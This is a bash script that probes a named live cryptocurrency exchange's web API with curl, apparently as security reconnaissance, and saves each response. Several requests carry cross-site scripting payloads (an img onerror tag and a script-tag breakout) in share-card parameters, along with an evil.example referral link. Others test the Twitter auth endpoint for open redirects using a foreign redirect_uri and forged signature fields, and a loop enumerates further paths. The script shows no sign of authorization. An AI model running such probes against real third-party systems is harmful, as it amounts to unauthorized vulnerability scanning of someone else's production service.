#!/bin/bash
set -u
OUT=/tmp/out; rm -rf "$OUT"; mkdir -p "$OUT"
B=https://exchange.synthetix.io
D="$OUT/api"; mkdir -p "$D"
g() { name="$1"; url="$2"; curl -sS -m 25 -D "$D/$name.hdr" -o "$D/$name.body" -w "$name code=%{http_code} size=%{size_download} ctype=%{content_type} redir=%{redirect_url}\n" "$url" 2>&1; }
echo "### START $(date -u +%FT%TZ)"
g leaderboard "$B/api/leaderboard"
g referral_teams "$B/api/referral-teams"
g referral_teamlead "$B/api/referral-teamlead?address=0x0000000000000000000000000000000000000000"
g referral_teammembers "$B/api/referral-teammembers?address=0x0000000000000000000000000000000000000000"
g market_insights_btc "$B/api/market-insights?symbol=BTC-USDT"
g market_insights_odd "$B/api/market-insights?symbol=%3Cb%3Exss%3C%2Fb%3E"
g market_cap "$B/api/market-cap?assets=BTC,ETH"
g funding_comparison "$B/api/funding-comparison"
g fear_greed "$B/api/fear-greed"
g altcoin "$B/api/altcoin-season"
g dvol "$B/api/dvol"
g global_metrics "$B/api/global-metrics"
g share_card_plain "$B/api/share-card?symbol=BTC-USDT&side=long&leverage=10&pnlPercent=5&entryPrice=1&priceValue=2&isPositive=true&variant=mobile&timestamp=2026-01-01"
g share_card_xss "$B/api/share-card?symbol=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E&side=long&leverage=10&pnlPercent=5&entryPrice=1&priceValue=2&isPositive=true&variant=mobile&timestamp=2026-01-01&referralCode=%22%3E%3Cscript%3Ealert(1)%3C/script%3E&referralLink=https%3A%2F%2Fevil.example&feeDiscountPercent=10"
g twitter_auth_noargs "$B/api/twitter/auth"
g twitter_auth_redir "$B/api/twitter/auth?address=0x0000000000000000000000000000000000000000&sub_account_id=1&session_address=0x0000000000000000000000000000000000000000&signature_r=0x00&signature_s=0x00&signature_v=27&expires_after=9999999999&redirect_uri=https%3A%2F%2Fexample.org%2Fcb"
g twitter_auth_redir2 "$B/api/twitter/auth?redirect_uri=https%3A%2F%2Fexample.org%2Fcb"
echo "### share-card via html img context headers"
curl -sS -m 25 -D - -o /dev/null "$B/api/share-card?symbol=BTC-USDT&side=long&leverage=10&pnlPercent=5&entryPrice=1&priceValue=2&isPositive=true&variant=mobile&timestamp=2026-01-01" | head -30
echo "### papi health + root"
curl -sS -m 20 -D "$D/papi_health.hdr" -o "$D/papi_health.body" -w 'papi_health code=%{http_code} size=%{size_download}\n' "https://papi.synthetix.io/health" || true
curl -sS -m 20 -D "$D/papi_v1.hdr" -o "$D/papi_v1.body" -w 'papi_v1 code=%{http_code} size=%{size_download}\n' "https://papi.synthetix.io/v1/info" || true
echo "### exchange misc"
for p in /api /api/ /api/v0 /api/human /api/glossary/Errors /charts /competition /teams /referrals /terms; do curl -sS -m 20 -D "$D/misc$(echo $p|tr '/' '_').hdr" -o "$D/misc$(echo $p|tr '/' '_').body" -w "$p code=%{http_code} size=%{size_download} ctype=%{content_type}\n" "$B$p"; done
echo "### DONE $(date -u +%FT%TZ)"
